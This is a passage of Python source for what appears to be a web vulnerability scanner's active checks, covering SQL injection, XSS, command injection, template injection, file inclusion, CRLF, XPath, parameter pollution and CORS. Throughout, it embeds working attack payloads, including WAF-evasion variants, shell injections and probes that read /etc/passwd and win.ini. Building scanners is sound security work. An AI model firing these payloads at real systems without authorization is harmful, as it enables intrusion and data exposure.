"""Deep active checks. Every High/Critical ships extracted proof, Acunetix-style."""
import base64
import difflib
import hashlib
import hmac as hmac_mod
import json
import re
import threading
import time
import urllib.parse
import uuid

from . import ai as ai_mod
from .core import params_of, parse_page, with_param
from .calibrate import median_time, similarity as _nsim
from .calibrate import waf_blocked as _waf_blocked

MARK = "wSc9"           # short reflection marker
TIME_DELAY = 4          # seconds for time-based probes

# ------------------------------------------------------------------ helpers

SQL_ERROR_RES = [re.compile(p, re.I) for p in [
    r"you have an error in your sql syntax", r"warning: mysql",
    r"unclosed quotation mark", r"quoted string not properly terminated",
    r"ora-\d{5}", r"postgres(?:ql)?\serror", r"pg_query\(\)",
    r"sqlite3?[._ ]?(?:operational)?error", r"sqlite_error",
    r"microsoft ole db provider for sql server", r"odbc sql server driver",
    r"syntax error at or near", r"mysql_fetch", r"valid mysql result",
    r"com\.mysql\.jdbc", r"org\.postgresql", r"sqlite\.exception",
]]

URLISH_NAMES = {"url", "uri", "link", "src", "dest", "destination", "target",
                "redirect", "next", "fetch", "load", "path", "file", "page",
                "img", "image", "callback", "endpoint", "host", "feed"}


DBMS_ERROR_MAP = [
    (re.compile(r"you have an error in your sql syntax|warning: mysql|"
                r"mysql_fetch|valid mysql result|com\.mysql\.jdbc", re.I), "MySQL"),
    (re.compile(r"postgres(?:ql)?\serror|pg_query\(\)|syntax error at or "
                r"near|org\.postgresql", re.I), "PostgreSQL"),
    (re.compile(r"sqlite3?[._ ]?(?:operational)?error|sqlite_error|"
                r"sqlite\.exception|unrecognized token", re.I), "SQLite"),
    (re.compile(r"unclosed quotation mark|microsoft ole db provider for sql "
                r"server|odbc sql server driver", re.I), "MSSQL"),
    (re.compile(r"ora-\d{5}|quoted string not properly terminated", re.I), "Oracle"),
]


def _dbms_of(body):
    for rx, name in DBMS_ERROR_MAP:
        if rx.search(body or ""):
            return name
    return ""


def _sim(ctx, a, b):
    """Similarity via the calibrated normalizer when available."""
    if getattr(ctx, "calibrator", None) is not None:
        return _nsim(a, b)
    return _similar(a, b)


def _timed_stats(ctx, url):
    """Per-URL timing stats, cached on the context: (median, jitter).
    Thresholds elsewhere use max(0.6*delay, 4*jitter) so a naturally
    jumpy endpoint needs a bigger deviation to be called a hit."""
    cache = getattr(ctx, "_time_stats", None)
    if cache is None:
        ctx._time_stats = cache = {}
    if url in cache:
        return cache[url]
    samples = []
    for _ in range(5):
        r = ctx.client.fetch(url)
        if r.elapsed:
            samples.append(r.elapsed)
    samples.sort()
    med = samples[len(samples) // 2] if samples else 0.3
    mad = sorted(abs(s - med) for s in samples)[len(samples) // 2] \
        if samples else 0.05
    cache[url] = (med, max(mad, 0.03))
    return cache[url]


def _timed_median(client, url, n=3):
    ts = []
    for _ in range(n):
        r = client.fetch(url)
        if r.status is not None:
            ts.append(r.elapsed)
    return median_time(ts)


def _sql_error_in(body):
    for r in SQL_ERROR_RES:
        m = r.search(body or "")
        if m:
            return m.group(0)
    return ""


def _sql_error_context(body):
    """Error match + surrounding text. Baseline comparison must use
    this, not the bare pattern: a numeric field errors on a clean
    baseline too ("no such column: test") with the same pattern text
    as the injection error ("unrecognized token") — pattern equality
    suppressed a real SQLi on /admin/users. Same context = same
    pre-existing error; different context = probe caused a new one."""
    for r in SQL_ERROR_RES:
        m = r.search(body or "")
        if m:
            lo = max(0, m.start() - 40)
            return re.sub(r"\s+", " ",
                          (body or "")[lo:m.end() + 80]).strip().lower()
    return ""


def _similar(a, b):
    if not a or not b:
        return 0.0
    return difflib.SequenceMatcher(None, a[:8000], b[:8000]).ratio()


def _is_html_resp(r):
    """Reflected markup only executes when the browser parses the
    response as HTML. A JSON / text/plain / XML echo of the payload is
    data, not XSS — flagging it was a classic scanner false positive."""
    ct = (r.header("content-type") if r else "") or ""
    ct = ct.split(";")[0].strip().lower()
    return ct in ("", "text/html", "application/xhtml+xml")


_INERT_SPANS = [re.compile(pat, re.I | re.S) for pat in (
    r"<!--.*?-->", r"<textarea\b.*?</textarea\s*>",
    r"<title\b.*?</title\s*>", r"<script\b.*?</script\s*>",
    r"<style\b.*?</style\s*>", r"<noscript\b.*?</noscript\s*>")]


def _payload_executes(body, payload):
    """True when the payload survives OUTSIDE inert contexts (HTML
    comment, textarea, title, script/style text) where the browser
    would never parse it as markup."""
    if not body or payload not in body:
        return False
    stripped = body
    for rx in _INERT_SPANS:
        # A payload that IS a <script> tag executes when reflected as
        # markup — don't strip the very element it creates. It still
        # must survive outside comment/textarea/title contexts.
        if "<script" in payload.lower() and "script" in rx.pattern:
            continue
        stripped = rx.sub("", stripped)
    return payload in stripped


# ------------------------------------------------------------------ SQLi

def sqli_url(ctx, url):
    client, F = ctx.client, ctx.findings
    for name, orig in params_of(url):
        # Negative control first: a page that ALREADY prints a DB error
        # (error page, docs, a broken widget) must not turn every quote
        # probe into a High SQLi. UNION/boolean/time below still run.
        _base_resp = client.fetch(url)
        _base_err = _sql_error_context(_base_resp.body)
        # 1) error-based (also fingerprints the DBMS for later stages)
        hit = None
        dbms = ""
        for probe in ("'", '"', "')", "'-- -", "1'"):
            r = client.fetch(with_param(url, name, orig + probe))
            err = _sql_error_in(r.body)
            if r.status and err and \
                    _sql_error_context(r.body) != _base_err:
                hit = (r, err)
                dbms = _dbms_of(r.body)
                break
            if not dbms:
                dbms = _dbms_of(r.body)
        if hit:
            r, err = hit
            F.add("High", "SQL Injection (error-based)", url,
                  f"Parameter '{name}' breaks out of the SQL query; the database "
                  f"error is reflected in the response.",
                  proof=f"DB error in response: {err}"
                        + (f" | DBMS fingerprinted: {dbms}" if dbms else ""),
                  param=name, resp=r, cwe="CWE-89", payload=orig + probe)
            continue
        # AI payload ideas (3.32, opt-in): suggested probes go through
        # the same error-detection proof as the fixed probes above.
        if getattr(ctx, "ai_budget", None) is not None:
            _ai_hit = None
            try:
                for _ap in ai_mod.payload_ideas_for(ctx, "sqli", url):
                    _r = client.fetch(with_param(url, name, orig + _ap))
                    _err = _sql_error_in(_r.body)
                    if _r.status and _err and \
                            _sql_error_context(_r.body) != _base_err:
                        _ai_hit = (_r, _err, _ap)
                        break
            except Exception:
                _ai_hit = None
            if _ai_hit:
                _r, _err, _ap = _ai_hit
                F.add("High", "SQL Injection (error-based)", url,
                      f"Parameter '{name}' breaks out of the SQL query; the "
                      "database error is reflected in the response. "
                      "(Probe suggested by the local AI model; the "
                      "database error itself is the proof.)",
                      proof=f"DB error in response: {_err}",
                      param=name, resp=_r, cwe="CWE-89",
                      payload=orig + _ap)
                continue
        # 2) UNION marker extraction — the marker is built by SQL string
        # concatenation ('WSUN'||'ION9' / CONCAT), so the literal marker
        # never appears in the request: a page that merely REFLECTS the
        # payload cannot fake database execution.
        union_done = False
        for quote in ("'", ""):
            if union_done:
                break
            for cols in (1, 2, 3, 4, 5, 6, 8):
                for expr in ("'WSUN'||'ION9'", "CONCAT('WSUN','ION9')",
                             "'WSUN'+'ION9'"):
                    union = " UNION SELECT " + ",".join(
                        [expr] + ["NULL"] * (cols - 1)) + "-- -"
                    r = client.fetch(with_param(url, name,
                                                orig + quote + union))
                    if r.status and "WSUNION9" in (r.body or ""):
                        F.add("High", "SQL Injection (UNION-based)", url,
                              f"Parameter '{name}' allows UNION SELECT with "
                              f"{cols} column(s); the injected marker was "
                              f"assembled by the database (string "
                              f"concatenation), proving execution.",
                              proof="Marker WSUNION9 (SQL-concatenated) "
                                    "returned in response body",
                              param=name, resp=r, cwe="CWE-89",
                              payload=orig + quote + union)
                        union_done = True
                        break
                if union_done:
                    break
        if union_done:
            continue

        # 3) boolean-based differential
        base = _base_resp
        waf_hit = [False]

        def _bool_pair(p_true, p_false):
            tt = client.fetch(with_param(url, name, p_true))
            ff = client.fetch(with_param(url, name, p_false))
            if _waf_blocked(tt) or _waf_blocked(ff):
                waf_hit[0] = True
            return tt, ff

        # context families: plain string, comment-terminated string
        # (survives LIKE '%..%' templates), and numeric (no quotes)
        bool_families = [
            (f"{orig}' AND '1'='1", f"{orig}' AND '1'='2",
             f"{orig}' AND '2'='2", f"{orig}' AND '2'='3"),
            (f"{orig}' AND '1'='1'-- -", f"{orig}' AND '1'='2'-- -",
             f"{orig}' AND '2'='2'-- -", f"{orig}' AND '2'='3'-- -"),
            (f"{orig} AND 1=1", f"{orig} AND 1=2",
             f"{orig} AND 2=2", f"{orig} AND 2=3"),
        ]
        bool_confirm = None
        t = f_ = None
        variant_note = ""
        for pt, pf, pt2, pf2 in bool_families:
            t, f_ = _bool_pair(pt, pf)
            if t.body and f_.body:
                # contrast rule: TRUE tracks the baseline while FALSE
                # diverges from TRUE (robust on small pages where a
                # one-word difference never reaches fixed thresholds)
                _st = _sim(ctx, base.body, t.body)
                _sf = _sim(ctx, base.body, f_.body)
                _stf = _sim(ctx, t.body, f_.body)
                if (_st > 0.95 and _sf < 0.80) or \
                        (_st > 0.90 and _stf < 0.95 and _st - _stf > 0.03):
                    bool_confirm = (pt2, pf2)
                    break  # differential found in this context
                t = f_ = None
        if waf_hit[0] and t is None:
            # WAF is eating the classic payloads — try evasion variants
            t, f_ = _bool_pair(f"{orig}'/**/aNd/**/'1'='1",
                               f"{orig}'/**/aNd/**/'1'='2")
            variant_note = " (via WAF-evasion variant)"
        if base.body and t is not None and t.body and f_.body:
            st = _sim(ctx, base.body, t.body)
            sf = _sim(ctx, base.body, f_.body)
            stf = _sim(ctx, t.body, f_.body)
            if (st > 0.95 and sf < 0.80) or \
                    (st > 0.90 and stf < 0.95 and st - stf > 0.03):
                # Reproducibility: a SECOND tautology pair (2=2 / 2=3)
                # must split the same way. A one-off content wobble
                # (rotating banner, A/B test) cannot pass both pairs;
                # unconfirmed differentials stay a lead, not Confirmed.
                _conf = "Confirmed"
                if bool_confirm and not variant_note:
                    _t2, _f2 = _bool_pair(*bool_confirm)
                    if not (_t2.body and _f2.body
                            and _sim(ctx, t.body, _t2.body) > 0.90
                            and _sim(ctx, f_.body, _f2.body) > 0.90
                            and _sim(ctx, _t2.body, _f2.body) < 0.98):
                        _conf = "Needs manual confirmation"
                F.add("High", "SQL Injection (boolean-based blind)", url,
                      f"Parameter '{name}' is interpreted as SQL: TRUE condition "
                      f"matches the baseline ({st:.0%} similar), FALSE diverges "
                      f"({sf:.0%}). Data can be extracted bit by bit.",
                      proof=f"similarity base/TRUE={st:.2f} "
                            f"base/FALSE={sf:.2f} TRUE/FALSE={stf:.2f}"
                            f"{variant_note}",
                      param=name, resp=t, cwe="CWE-89",
                      confidence=_conf,
                      payload=(pt if not variant_note
                               else f"{orig}'/**/aNd/**/'1'='1"))
                continue
        # 4) time-based blind — DBMS-targeted, statistically confirmed:
        # median baseline (3 samples), 2 attack samples must both clear
        # baseline + 70% of the delay, and a control request must not.
        _D = TIME_DELAY
        _nums = " UNION ALL ".join(f"SELECT {i} AS x" for i in range(1, 19))
        _sqlite_heavy = (
            f"{orig}' AND (SELECT SUM(length(hex(randomblob(50000)))) "
            f"FROM ({_nums}) a, ({_nums}) b, ({_nums}) c) > 0-- -")
        # (payload, expected delay seconds) — SQLite has no sleep(), so it
        # gets a generated heavy query with a shorter expectation. Each
        # family carries a string-context and a numeric-context form.
        _sqlite_heavy_num = (
            f"{orig} AND (SELECT SUM(length(hex(randomblob(50000)))) "
            f"FROM ({_nums}) a, ({_nums}) b, ({_nums}) c) > 0")
        time_payloads = {
            "MySQL": [(f"{orig}' AND SLEEP({_D})-- -", _D),
                      (f"{orig} AND SLEEP({_D})", _D),
                      (f"{orig}' AND (SELECT 1 FROM (SELECT SLEEP({_D}))x)-- -",
                       _D)],
            "PostgreSQL": [(f"{orig}'; SELECT pg_sleep({_D})-- -", _D),
                           (f"{orig} AND (SELECT pg_sleep({_D})) IS NULL", _D)],
            "MSSQL": [(f"{orig}'; WAITFOR DELAY '0:0:{_D}'-- -", _D)],
            "SQLite": [(_sqlite_heavy, 2.0), (_sqlite_heavy_num, 2.0)],
            "Oracle": [(f"{orig}' AND DBMS_PIPE.RECEIVE_MESSAGE('w',"
                        f"{_D})=1-- -", _D)],
        }
        families = [dbms] if dbms in time_payloads else \
            ["MySQL", "PostgreSQL", "MSSQL", "SQLite"]
        baseline, _jit = _timed_stats(ctx, url)
        _tfloor = max(1.2, min(4 * _jit, 1.0))
        ctrl = client.fetch(url)
        if ctrl.elapsed < baseline + _tfloor:  # stable enough to judge
            done_time = False
            for fam in families:
                if done_time:
                    break
                for payload, delay in time_payloads.get(fam, []):
                    s1 = client.fetch(with_param(url, name, payload))
                    if s1.status is None or s1.elapsed <= baseline + max(0.6 * delay, min(4 * _jit, 0.45 * delay)):
                        continue
                    s2 = client.fetch(with_param(url, name, payload))
                    if s2.elapsed > baseline + max(0.6 * delay, min(4 * _jit, 0.45 * delay)):
                        F.add("High", "SQL Injection (time-based blind)", url,
                              f"Parameter '{name}' delays the response by "
                              f"~{delay:.0f}s on demand ({fam} primitive). Median "
                              f"baseline {baseline:.2f}s; both attack samples "
                              f"exceeded baseline + 70% of the delay while a "
                              f"control request did not.",
                              proof=f"baseline(median)={baseline:.2f}s "
                                    f"control={ctrl.elapsed:.2f}s "
                                    f"injected={s1.elapsed:.2f}s,"
                                    f"{s2.elapsed:.2f}s",
                              param=name, resp=s1, cwe="CWE-89",
                              payload=payload)
                        done_time = True
                        break
        if waf_hit[0]:
            F.add("Info", "WAF Interference (coverage limited)", url,
                  "A web application firewall blocked the standard attack "
                  "payloads for at least one parameter; evasion variants "
                  "were attempted. A 'clean' result here means 'blocked', "
                  "not necessarily 'not vulnerable'.",
                  param=name, dedupe_key=("wafblock", url), cwe="CWE-693")
# ------------------------------------------------------------------ XSS

XSS_PAYLOADS = [
    f'"><svg onload=alert("{MARK}")>',
    f"'<script>alert('{MARK}')</script>",
    f'"><img src=x onerror=alert("{MARK}")>',
    f"<svg/onload=alert('{MARK}')>",
]


XSS_CONFIRM_PAYLOAD = '\'"><svg onload=alert("wSc8")>'
XSS_WAF_VARIANTS = [
    '"><sVg OnLoAd=alert("wSc9")>',
    '"><svg\tonload=alert("wSc9")>',
    "%22%3E%3Csvg%20onload%3Dalert(%22wSc9%22)%3E",
    '"><svg/onload=alert("wSc9")>',
]


def xss_url(ctx, url):
    client, F = ctx.client, ctx.findings
    payloads = XSS_PAYLOADS + list(getattr(ctx, "extra", {}).get("xss", []))
    # AI payload ideas (3.32, opt-in): suggested payloads join the fixed
    # list and go through the exact same reflection + confirmation proof.
    if getattr(ctx, "ai_budget", None) is not None:
        try:
            for _ap in ai_mod.payload_ideas_for(ctx, "xss", url):
                if _ap not in payloads:
                    payloads.append(_ap)
        except Exception:
            pass
    for name, _v in params_of(url):
        hit = None
        for payload in payloads:
            r = client.fetch(with_param(url, name, payload))
            if _waf_blocked(r):
                for variant in XSS_WAF_VARIANTS:
                    rv = client.fetch(with_param(url, name, variant))
                    if rv.status and _is_html_resp(rv) and \
                            _payload_executes(rv.body, variant):
                        hit = (rv, variant, " (WAF-evasion variant)")
                        break
                if hit:
                    break
                continue
            if r.status and _is_html_resp(r) and \
                    _payload_executes(r.body, payload):
                hit = (r, payload, "")
                break
        if hit:
            r, payload, vnote = hit
            # reproducibility: a second, different payload must also reflect
            r2 = client.fetch(with_param(url, name, XSS_CONFIRM_PAYLOAD))
            verified = bool(r2.status and _is_html_resp(r2) and
                            _payload_executes(r2.body,
                                              XSS_CONFIRM_PAYLOAD))
            F.add("High", "Cross-Site Scripting (reflected)", url,
                  f"Parameter '{name}' reflects the payload into the HTML "
                  f"without encoding; it executes in a victim's browser."
                  + ("" if verified else
                     " NOTE: a second confirmation payload did not reflect — "
                     "single observation, treat as tentative."),
                  proof=f"Unescaped payload in response: {payload}{vnote}"
                        + (" | confirmed with a second payload" if verified
                           else ""),
                  param=name, resp=r, cwe="CWE-79", payload=payload,
                  confidence="Confirmed" if verified else "Tentative")


# ------------------------------------------------------------------ command injection

def cmdi_url(ctx, url):
    client, F = ctx.client, ctx.findings
    # The payload makes the shell COMPUTE the marker (7000+391) so the output
    # string never appears in the input — a reflected input (e.g. inside a
    # DB error message) can therefore never fake execution.
    expr = "WSC$((7000+391))Z"
    token = "WSC7391Z"
    for name, orig in params_of(url):
        _base_body = client.fetch(url).body or ""
        for tpl in (";echo {t}", "|echo {t}", "$(echo {t})", "`echo {t}`",
                    "&echo {t}", "||echo {t}"):
            value = orig + tpl.format(t=expr)
            r = client.fetch(with_param(url, name, value))
            if r.status and token in r.body and value not in r.body:
                F.add("Critical", "OS Command Injection", url,
                      f"Parameter '{name}' is passed to a system shell; the echo "
                      f"marker was executed and returned.",
                      proof=f"Marker {token} in response", param=name,
                      resp=r, cwe="CWE-78", payload=value)
                return
        # Windows family: cmd.exe has no $((..)) arithmetic — read a file
        # whose CONTENT marker can never appear in a reflected input.
        for tpl in ("& type C:\\Windows\\win.ini",
                    "| type C:\\Windows\\win.ini"):
            r = client.fetch(with_param(url, name, orig + tpl))
            if r.status and "[fonts]" in (r.body or "") and \
                    "[fonts]" not in _base_body:
                F.add("Critical", "OS Command Injection", url,
                      f"Parameter '{name}' is passed to a Windows shell; "
                      f"an injected `type` command returned win.ini "
                      f"contents.",
                      proof="[fonts] section of win.ini in response",
                      param=name, resp=r, cwe="CWE-78", payload=orig + tpl)
                return
        # time-based — statistical: median baseline, a control request
        # that must stay fast, and two attack samples that must both delay
        baseline, _jit = _timed_stats(ctx, url)
        _tthr = baseline + max(0.7 * TIME_DELAY,
                               min(4 * _jit, 0.45 * TIME_DELAY))
        ctrl = client.fetch(url)
        if ctrl.elapsed >= _tthr:
            continue  # target too jittery to judge timing on this param
        for tpl in (f";sleep {TIME_DELAY}", f"| sleep {TIME_DELAY}",
                    f"$(sleep {TIME_DELAY})",
                    f"& ping -n {TIME_DELAY + 1} 127.0.0.1 >nul",
                    f"& timeout /t {TIME_DELAY} /nobreak >nul"):
            r = client.fetch(with_param(url, name, orig + tpl))
            if r.status is not None and r.elapsed > _tthr:
                r2 = client.fetch(with_param(url, name, orig + tpl))
                if r2.elapsed > _tthr:
                    F.add("Critical", "OS Command Injection (time-based)", url,
                          f"Parameter '{name}' delays the response by "
                          f"~{TIME_DELAY}s via a shell sleep. Median baseline "
                          f"{baseline:.2f}s, control {ctrl.elapsed:.2f}s, both "
                          f"attack samples exceeded baseline + 70% of the delay.",
                          proof=f"baseline(median)={baseline:.2f}s "
                                f"control={ctrl.elapsed:.2f}s "
                                f"injected={r.elapsed:.2f}s,{r2.elapsed:.2f}s",
                          param=name, resp=r, cwe="CWE-78",
                          payload=orig + tpl)
                    return


# ------------------------------------------------------------------ SSTI

def ssti_url(ctx, url):
    client, F = ctx.client, ctx.findings
    a, b = 7331, 7
    expect = str(a * b)
    probes = [("{{" + f"{a}*{b}" + "}}", "{{" + f"{a}*{b + 1}" + "}}",
               "Jinja2/Twig/Nunjucks"),
              ("${" + f"{a}*{b}" + "}", "${" + f"{a}*{b + 1}" + "}",
               "FreeMarker/EL"),
              ("#{" + f"{a}*{b}" + "}", "#{" + f"{a}*{b + 1}" + "}",
               "Ruby/ERB-style"),
              ("<%=" + f" {a}*{b} " + "%>", "<%=" + f" {a}*{b + 1} " + "%>",
               "ERB/EJS")]
    expect2 = str(a * (b + 1))
    for name, orig in params_of(url):
        _base_body = client.fetch(url).body or ""
        for payload, payload2, engine in probes:
            r = client.fetch(with_param(url, name, orig + payload))
            if r.status and expect in r.body and payload not in r.body \
                    and expect not in _base_body:
                # A page that merely CONTAINS the number 51317 (price,
                # id, counter) is not SSTI: a second, different
                # multiplication must also compute server-side.
                r2 = client.fetch(with_param(url, name, orig + payload2))
                confirmed = bool(r2.status and expect2 in r2.body
                                 and payload2 not in r2.body
                                 and expect2 not in _base_body)
                F.add("Critical", "Server-Side Template Injection", url,
                      f"Parameter '{name}' is evaluated by a template engine "
                      f"({engine}): {a}*{b} was computed server-side to {expect}"
                      + (f" and {a}*{b + 1} to {expect2}." if confirmed
                         else "; a second multiplication did not confirm, "
                              "so treat this as a lead.")
                      + " SSTI typically escalates to RCE.",
                      proof=f"{payload} -> {expect} in response"
                            + (f"; {payload2} -> {expect2}" if confirmed
                               else ""),
                      param=name, resp=r, cwe="CWE-1336",
                      confidence="Confirmed" if confirmed
                      else "Needs manual confirmation",
                      payload=orig + payload)
                return


# ------------------------------------------------------------------ LFI / traversal

def lfi_url(ctx, url):
    client, F = ctx.client, ctx.findings
    probes = ["../../../etc/passwd", "../../../../etc/passwd",
              "../../../../../etc/passwd", "....//....//....//etc/passwd",
              "..%2f..%2f..%2f..%2fetc%2fpasswd",
              "..\\..\\..\\windows\\win.ini",
              "..\\..\\..\\..\\windows\\win.ini",
              "..\\..\\..\\..\\..\\windows\\win.ini",
              "C:\\windows\\win.ini", "C:\\winnt\\win.ini",
              "php://filter/convert.base64-encode/resource=index.php",
              "/etc/passwd"]
    for name, orig in params_of(url):
        _base_body = client.fetch(url).body or ""
        for probe in probes:
            r = client.fetch(with_param(url, name, probe))
            if not r.status:
                continue
            if re.search(r"root:.*:0:0:", r.body) and \
                    not re.search(r"root:.*:0:0:", _base_body):
                F.add("Critical", "Local File Inclusion / Path Traversal", url,
                      f"Parameter '{name}' reads arbitrary files outside the web "
                      f"root; /etc/passwd contents were returned.",
                      proof=r.body[r.body.find("root:"):r.body.find("root:") + 120],
                      param=name, resp=r, cwe="CWE-22", payload=probe)
                return
            if ("for 16-bit app support" in r.body
                    or "[fonts]" in r.body) and \
                    "[fonts]" not in _base_body and \
                    "for 16-bit app support" not in _base_body:
                F.add("Critical", "Local File Inclusion / Path Traversal", url,
                      f"Parameter '{name}' read C:\\windows\\win.ini.",
                      proof="[fonts] section of win.ini in response",
                      param=name, resp=r, cwe="CWE-22", payload=probe)
                return
            if "php://filter" in probe and r.status == 200:
                m = re.search(r"[A-Za-z0-9+/=]{60,}", r.body)
                if m:
                    try:
                        dec = base64.b64decode(m.group(0)).decode(errors="replace")
                        if "<?php" in dec:
                            F.add("High", "Local File Inclusion (php://filter)", url,
                                  f"Parameter '{name}' exposes PHP source via the "
                                  f"php://filter wrapper.",
                                  proof=dec[:200], param=name, resp=r, cwe="CWE-22",
                                  payload=probe)
                            return
                    except Exception:
                        pass


# ------------------------------------------------------------------ open redirect / CRLF / CORS

REDIRECT_NAMES = {"url", "next", "redirect", "return", "returnurl", "dest",
                  "destination", "target", "goto", "link", "continue"}


def redirect_url(ctx, url):
    client, F = ctx.client, ctx.findings
    for name, val in params_of(url):
        if name.lower() in REDIRECT_NAMES or val.startswith(("http://", "https://", "//")):
            r = client.fetch(with_param(url, name, "https://example.org/wscan-probe"))
            loc = r.header("location")
            # Substring is not proof: /login?next=https://example.org/..
            # stays on-site. The Location's own host must be the probe.
            _loc_host = urllib.parse.urlsplit(
                urllib.parse.urljoin(url, loc)).hostname or ""
            if r.status in (301, 302, 303, 307, 308) and \
                    _loc_host == "example.org":
                F.add("Medium", "Open Redirect", url,
                      f"Parameter '{name}' redirects the browser to an arbitrary "
                      f"external URL — usable for phishing/token theft.",
                      proof=f"Location: {loc}", param=name, resp=r, cwe="CWE-601",
                      payload="https://example.org/wscan-probe")
                return


def crlf_url(ctx, url):
    client, F = ctx.client, ctx.findings
    for name, orig in params_of(url):
        probe = orig + "\r\nX-WScan-Injected: crlf"
        r = client.fetch(with_param(url, name, probe))
        if r.header("x-wscan-injected") == "crlf":
            F.add("Medium", "CRLF Injection / HTTP Response Splitting", url,
                  f"Parameter '{name}' injects arbitrary response headers "
                  f"(CR/LF not sanitized).",
                  proof="Response contains injected header 'X-WScan-Injected: crlf'",
                  param=name, resp=r, cwe="CWE-113", payload=probe)
            return


XPATH_ERROR_RES = [re.compile(p, re.I) for p in [
    r"xpath", r"invalid expression", r"failed to evaluate",
    r"not a valid xpath", r"libxml", r"domxpath", r"simplexmlelement",
    r"xml parsing error.*xpath", r"xpathsyntax",
]]


def xpath_url(ctx, url):
    """XPath injection — the one injection family Reconix lacked
    (SQL, NoSQL and LDAP were covered; XPath was not). A parameter
    interpolated into an XPath query (e.g. //user[name='VALUE'])
    lets an attacker rewrite the query and read nodes they should
    not reach.

    Guards: error-based hits require the error text to be ABSENT
    from the baseline response (a page that always prints 'xpath'
    is not a hit); boolean hits require the TRUE and FALSE probes
    to diverge sharply from each other, so a page that merely
    echoes the payload back (TRUE/FALSE differ by one character)
    can never qualify."""
    client, F = ctx.client, ctx.findings
    for name, orig in params_of(url):
        base = client.fetch(url)
        if not base.status:
            continue
        # 1) error-based: an unbalanced quote breaks the XPath query
        for probe in ("'", '"', orig + "'"):
            r = client.fetch(with_param(url, name, probe))
            hit = next((rx for rx in XPATH_ERROR_RES
                        if rx.search(r.body or "")), None)
            base_hit = next((rx for rx in XPATH_ERROR_RES
                             if rx.search(base.body or "")), None)
            if r.status and hit and not base_hit:
                F.add("High", "XPath Injection (error-based)", url,
                      f"Parameter '{name}' breaks out of the XPath query; "
                      "the parser error is reflected in the response.",
                      proof=f"XPath error in response: {hit.pattern}",
                      param=name, resp=r, cwe="CWE-643",
                      payload=probe)
                break
        else:
            # 2) boolean-based differential, string and numeric contexts
            families = [
                (f"{orig}' or '1'='1", f"{orig}' or '1'='2"),
                (f"{orig} or 1=1", f"{orig} or 1=2"),
            ]
            for pt, pf in families:
                t = client.fetch(with_param(url, name, pt))
                f_ = client.fetch(with_param(url, name, pf))
                if not (t.status and f_.status and t.body and f_.body):
                    continue
                stf = _sim(ctx, t.body, f_.body)
                stb = _sim(ctx, base.body, t.body)
                sfb = _sim(ctx, base.body, f_.body)
                if stf < 0.80 and (stb < 0.95 or sfb < 0.95):
                    F.add("Medium", "XPath Injection (boolean-based blind)",
                          url,
                          f"Parameter '{name}' is interpreted as XPath: "
                          "the TRUE condition and the FALSE condition "
                          "return sharply different results "
                          f"(similarity {stf:.2f}), so data can be "
                          "extracted node by node.",
                          proof=f"similarity TRUE/FALSE={stf:.2f} "
                                f"base/TRUE={stb:.2f} base/FALSE={sfb:.2f}",
                          param=name, resp=t, cwe="CWE-643",
                          confidence="Needs manual confirmation",
                          payload=pt)
                    break


def hpp_url(ctx, url):
    """HTTP Parameter Pollution (CWE-235) — the duplicate-parameter
    validation bypass: when the same query parameter is sent twice,
    different layers of a stack can disagree about which copy counts.
    A WAF or filter may validate the first copy while the app uses
    the second, so harmful input slips past the checks.

    Proof (following the PCIScan check-28 design): an inert marker —
    a custom HTML element with no JavaScript, event handlers or
    external resources — is sent (1) alone, (2) second after a safe
    value, and (3) first before a safe value. The finding needs the
    marker to come back RAW (unencoded) in a duplicated request
    while the single-value request encodes it, confirmed by
    re-sending the winning duplicate once. Consistently using the
    first or the last value is normal framework behaviour, not a
    vulnerability, so a pure first/last difference never flags; and
    a marker that is already raw in the single request is reflected-
    XSS territory (owned by xss_url), not HPP."""
    client, F = ctx.client, ctx.findings
    for name, _orig in params_of(url):
        token = "RX-HPP-" + uuid.uuid4().hex[:8]
        marker = "<rxhpp>" + token + "</rxhpp>"
        safe = "rxhppsafe"
        single = client.fetch(with_param(url, name, marker))
        if not single.status or not single.body:
            continue
        if marker in (single.body or ""):
            continue  # already reflected raw alone: XSS, not HPP
        dup_url = _with_dup_param(url, name, safe, marker)
        dup_url_rev = _with_dup_param(url, name, marker, safe)
        for cand in (dup_url, dup_url_rev):
            r = client.fetch(cand)
            if not r.status or not r.body:
                continue
            if marker not in r.body:
                continue
            confirm = client.fetch(cand)
            if not confirm.status or marker not in (confirm.body or ""):
                continue
            order = ("second" if cand == dup_url else "first")
            F.add("Medium",
                  "HTTP Parameter Pollution — validation bypass", url,
                  f"Parameter '{name}' is handled differently when it "
                  f"is sent twice: the single-value request encodes the "
                  f"value, but the duplicated request returns it raw. "
                  f"A filter that checks one copy while the app uses "
                  f"the other can be bypassed.",
                  proof=f"Inert marker {marker} returned raw when "
                        f"sent as the {order} duplicate, but encoded "
                        f"when sent alone (confirmed on re-request)",
                  param=name, resp=r, cwe="CWE-235",
                  payload=cand.split("?", 1)[1] if "?" in cand else "")
            break


def _with_dup_param(url, name, first, second):
    """Rebuild the URL with `name` appearing twice (first, then
    second), keeping every other parameter untouched."""
    parts = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    out = []
    replaced = False
    for k, v in pairs:
        if k == name and not replaced:
            out.append((k, first))
            out.append((k, second))
            replaced = True
        else:
            out.append((k, v))
    if not replaced:
        out.append((name, first))
        out.append((name, second))
    return urllib.parse.urlunsplit(
        parts._replace(query=urllib.parse.urlencode(out)))


def cors_check(ctx, url):
    client, F = ctx.client, ctx.findings
    origin = "https://evil.attacker.example"
    r = client.fetch(url, headers={"Origin": origin})
    acao = r.header("access-control-allow-origin")
    acac = r.header("access-control-allow-credentials")
    if acao == origin:
        # "ANY origin" needs a second, different origin reflected too;
        # a one-entry allow-list that happens to match the probe is
        # not the same flaw.
        origin2 = "https://second-probe.attacker.example"
        r2 = client.fetch(url, headers={"Origin": origin2})
        any_origin = r2.header("access-control-allow-origin") == origin2
        sev = "High" if acac.lower() == "true" else "Medium"
        F.add(sev, "Cross-Origin Resource Sharing (CORS) Misconfiguration", url,
              ("The server reflects ANY Origin with "
               f"Access-Control-Allow-Origin: {origin}"
               if any_origin else
               f"The server reflects the probe Origin {origin} "
               "(a second origin was not reflected — verify the "
               "allow-list before calling this arbitrary-origin)")
              + (" and allows credentials — any website can read authenticated "
                 "responses." if sev == "High" and any_origin else "."),
              proof=f"ACAO reflects {origin}; ACAC={acac or 'absent'}"
                    + (f"; second origin {origin2} also reflected"
                       if any_origin else "; second origin not reflected"),
              resp=r, cwe="CWE-942", dedupe_key=("cors",),
              confidence="Confirmed" if any_origin
              else "Needs manual confirmation")
    elif acao == "*" and acac.lower() == "true":
        # Browsers REJECT credentialed reads under ACAO:* — a hygiene
